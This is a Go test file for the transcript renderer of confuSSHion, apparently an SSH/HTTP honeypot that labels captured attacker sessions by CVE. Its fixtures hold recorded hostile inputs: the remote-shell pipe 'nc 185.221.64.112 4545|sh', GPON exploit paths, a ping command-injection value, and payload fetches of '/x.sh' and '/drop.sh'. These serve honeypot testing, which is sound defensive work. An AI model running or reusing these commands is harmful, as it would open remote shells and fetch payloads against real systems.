package web

import (
	"strings"
	"testing"

	"github.com/tstromberg/confuSSHion/pkg/ingest"
	"github.com/tstromberg/confuSSHion/pkg/master/store"
)

func TestHTTPRequestEvidenceSeparatesNextStageUploadAndShell(t *testing.T) {
	sess := &store.Session{
		AuthMethod: "http/nextjs-action",
		Events: []ingest.Event{
			{Kind: "http", LoginSID: "one", Output: "POST /login?token=hidden HTTP/1.1\n\nInert fixture labels: _prefix __proto__ constructor prototype.emit"},
			{Kind: "http-upload", LoginSID: "one", Output: `filename="fixture.bin" captured_bytes=154 sha256=example partial=true stored=true`},
			{Kind: "http-response", LoginSID: "one", Output: "status=303 body_bytes=10 streamed=false\nbody=hidden"},
			{Kind: "http", LoginSID: "two", Input: "POST /login?token=other"},
			{Kind: "cmd", LoginSID: "two", Input: "printf 'hello'", Output: "hello"},
		},
	}
	blocks := transcriptBlocks(sess)
	if len(blocks) != 2 {
		t.Fatalf("got %d blocks, want 2", len(blocks))
	}
	first, second := blocks[0], blocks[1]
	if first.Request == nil || first.Request.CVE != "CVE-2025-55182" || first.Request.Path != "/login" ||
		first.Request.Status != 303 || first.Term != nil || len(first.Request.Actions) != 2 {
		t.Fatalf("first block = %+v / %+v", first.Request, first.Term)
	}
	if upload, stage := first.Request.Actions[0], first.Request.Actions[1]; upload.Code != "fixture.bin" ||
		upload.Detail != "154 bytes captured (partial upload)" || stage.Label != "Next stage" {
		t.Fatalf("actions = %+v", first.Request.Actions)
	}
	if second.Request == nil || second.Request.CVE != "" || second.Term == nil || len(second.Term.Lines) != 2 ||
		second.Term.Lines[0].Text != "printf 'hello'" || second.Term.Lines[1].Text != "hello" {
		t.Fatalf("second block = %+v / %+v", second.Request, second.Term)
	}
	thumb := thumbTerm(sess, sess.Events[:1])
	if len(thumb.Lines) != 1 || thumb.Lines[0].Text != "POST /login · CVE-2025-55182" {
		t.Fatalf("thumbnail = %+v", thumb.Lines)
	}
}

func TestHTTPRequestEvidenceDoesNotAttachAnUnmatchedShellEvent(t *testing.T) {
	sess := &store.Session{AuthMethod: "https/geoserver-exploit", Events: []ingest.Event{
		{Kind: "http", LoginSID: "one", Input: "POST https://sample.invalid/a%2Fb?omit=token"},
		{Kind: "cmd", LoginSID: "other", Input: "echo separate"},
	}}
	blocks := transcriptBlocks(sess)
	if len(blocks) != 2 || blocks[0].Request == nil || blocks[0].Request.Path != "/a%2Fb" ||
		blocks[0].Term != nil || blocks[1].Request != nil || blocks[1].Term == nil {
		t.Fatalf("blocks = %+v", blocks)
	}
	if lines := blocks[1].Term.Lines; len(lines) != 1 || !strings.Contains(lines[0].Text, "echo separate") {
		t.Fatalf("standalone terminal = %+v", lines)
	}
}

func TestHTTPRequestEvidenceLabelsNemesIIS(t *testing.T) {
	sess := &store.Session{
		AuthMethod: "http/iis-nemesiis",
		Events: []ingest.Event{
			{Kind: "http", LoginSID: "one", Input: "GET /(X(A))/test/default.aspx"},
			{Kind: "cmd", LoginSID: "one", Input: "whoami", Output: `iis apppool\defaultapppool`},
		},
	}
	blocks := transcriptBlocks(sess)
	if len(blocks) != 1 || blocks[0].Request == nil {
		t.Fatalf("blocks = %+v", blocks)
	}
	if blocks[0].Request.CVE != "CVE-2026-142748" || blocks[0].Request.Name != "NemesIIS ASP.NET code injection" {
		t.Errorf("request = %+v", blocks[0].Request)
	}
}

func TestHTTPRequestEvidenceLabelsBoaForms(t *testing.T) {
	sysCmd := &store.Session{
		AuthMethod: "http/netlink-gpon-rce",
		Events: []ingest.Event{
			{Kind: "http", LoginSID: "one", Input: "POST /boaform/adminformLogout//boaform/admin/formSysCmd"},
			{Kind: "cmd", LoginSID: "one", Input: "nc 185.221.64.112 4545|sh"},
			{Kind: "xfer", LoginSID: "one", Output: `tool=nc target="185.221.64.112:4545" rx=0 tx=0 duration_ms=10002 status="connection timed out"`},
			{Kind: "http-response", LoginSID: "one", Output: "status=302 body_bytes=0 streamed=false"},
		},
	}
	blocks := transcriptBlocks(sysCmd)
	if len(blocks) != 1 || blocks[0].Request == nil || blocks[0].Term == nil {
		t.Fatalf("blocks = %+v", blocks)
	}
	if blocks[0].Request.CVE != "" || blocks[0].Request.Name != "Netlink GPON formSysCmd command injection" {
		t.Errorf("formSysCmd request = %+v, want empty CVE and formSysCmd name", blocks[0].Request)
	}
	if len(blocks[0].Term.Lines) != 2 || blocks[0].Term.Lines[1].Kind != "note" ||
		blocks[0].Term.Lines[1].Text != "[nc 185.221.64.112:4545 — 0 B transferred · connection timed out (10s)]" {
		t.Errorf("formSysCmd terminal lines = %+v", blocks[0].Term.Lines)
	}

	ping := &store.Session{
		AuthMethod: "http/netlink-gpon-rce",
		Events: []ingest.Event{
			{Kind: "http", LoginSID: "two", Input: "POST /boaform/admin/formPing"},
			{Kind: "cmd", LoginSID: "two", Input: "ping -c 4 127.0.0.1; id"},
		},
	}
	pingBlocks := transcriptBlocks(ping)
	if len(pingBlocks) != 1 || pingBlocks[0].Request == nil ||
		pingBlocks[0].Request.CVE != "CVE-2020-8958" || pingBlocks[0].Request.Name != "GPON diagnostics injection" {
		t.Errorf("formPing blocks = %+v", pingBlocks)
	}
}

func TestXferRenderingAcrossToolsAndCardFallback(t *testing.T) {
	cases := []struct {
		raw  string
		want string
	}{
		{
			raw:  `tool=nc target="185.221.64.112:4545" rx=1536 tx=84 duration_ms=420`,
			want: "nc 185.221.64.112:4545 — 1.5 KB received, 84 B sent (400ms)",
		},
		{
			raw:  `tool=scp target="/tmp/bot" rx=4096 tx=0 duration_ms=50`,
			want: "scp /tmp/bot — 4.0 KB received",
		},
		{
			raw:  `tool=sftp rx=0 tx=0 duration_ms=250`,
			want: "sftp — 0 B transferred (300ms)",
		},
		{
			raw:  `tool=curl target="http://1.2.3.4/x.sh" rx=2048 tx=0 duration_ms=310 status="200 OK"`,
			want: "curl http://1.2.3.4/x.sh — 200 OK · 2.0 KB received (300ms)",
		},
		{
			raw:  `tool=sftp rx=0 tx=0 omitted=2`,
			want: "sftp — 0 B transferred · 2 additional transfers omitted",
		},
	}
	for _, tc := range cases {
		if got := formatXferNote(tc.raw); got != tc.want {
			t.Errorf("formatXferNote(%q) = %q, want %q", tc.raw, got, tc.want)
		}
	}

	// Out-of-band transfer on an HTTP request with no shell command renders on the HTTP card.
	noShell := &store.Session{
		AuthMethod: "http/nextjs-action",
		Events: []ingest.Event{
			{Kind: "http", LoginSID: "one", Input: "POST /"},
			{Kind: "xfer", LoginSID: "one", Output: `tool=url-fetch target="http://1.2.3.4/drop.sh" rx=0 tx=0 duration_ms=2000 status="connection refused"`},
		},
	}
	blocks := transcriptBlocks(noShell)
	if len(blocks) != 1 || blocks[0].Request == nil || blocks[0].Term != nil || len(blocks[0].Request.Actions) != 1 {
		t.Fatalf("no-shell blocks = %+v", blocks)
	}
	act := blocks[0].Request.Actions[0]
	if act.Label != "Transfer" || act.Code != "http://1.2.3.4/drop.sh" || !strings.Contains(act.Detail, "connection refused") {
		t.Errorf("action = %+v", act)
	}

	// Legacy SCP/SFTP sessions without xfer events fall back to session RX/TX bytes.
	legacySFTP := &store.Session{
		Env:     "opensuse-leap",
		OS:      "openSUSE Leap 15.6 x86_64",
		User:    "root",
		RXBytes: 2048,
		TXBytes: 512,
		Events:  []ingest.Event{{Kind: "sftp", Input: "sftp"}},
	}
	term := transcriptTerm(legacySFTP)
	if len(term.Lines) != 2 || term.Lines[1].Kind != "note" || term.Lines[1].Text != "[sftp — 2.0 KB received, 512 B sent]" {
		t.Errorf("legacy sftp lines = %+v", term.Lines)
	}
}

func TestHTTPRequestEvidenceLabelsLaravelTokenBypass(t *testing.T) {
	sess := &store.Session{
		AuthMethod: "http/laravel-token-bypass",
		Events: []ingest.Event{
			{Kind: "http", LoginSID: "one", Input: "GET /api/user"},
			{Kind: "http-submission", LoginSID: "one", Output: "GET /api/user\n{\"api_token\":1}"},
			{Kind: "http-response", LoginSID: "one", Output: "status=200 body_bytes=220 streamed=false"},
		},
	}
	blocks := transcriptBlocks(sess)
	if len(blocks) != 1 || blocks[0].Request == nil || len(blocks[0].Request.Actions) != 1 {
		t.Fatalf("blocks = %+v", blocks)
	}
	req := blocks[0].Request
	if req.CVE != "CVE-2026-114509" || req.Name != "Laravel TokenGuard authentication bypass" ||
		req.Actions[0].Label != "Auth bypass" {
		t.Errorf("request = %+v", req)
	}
}
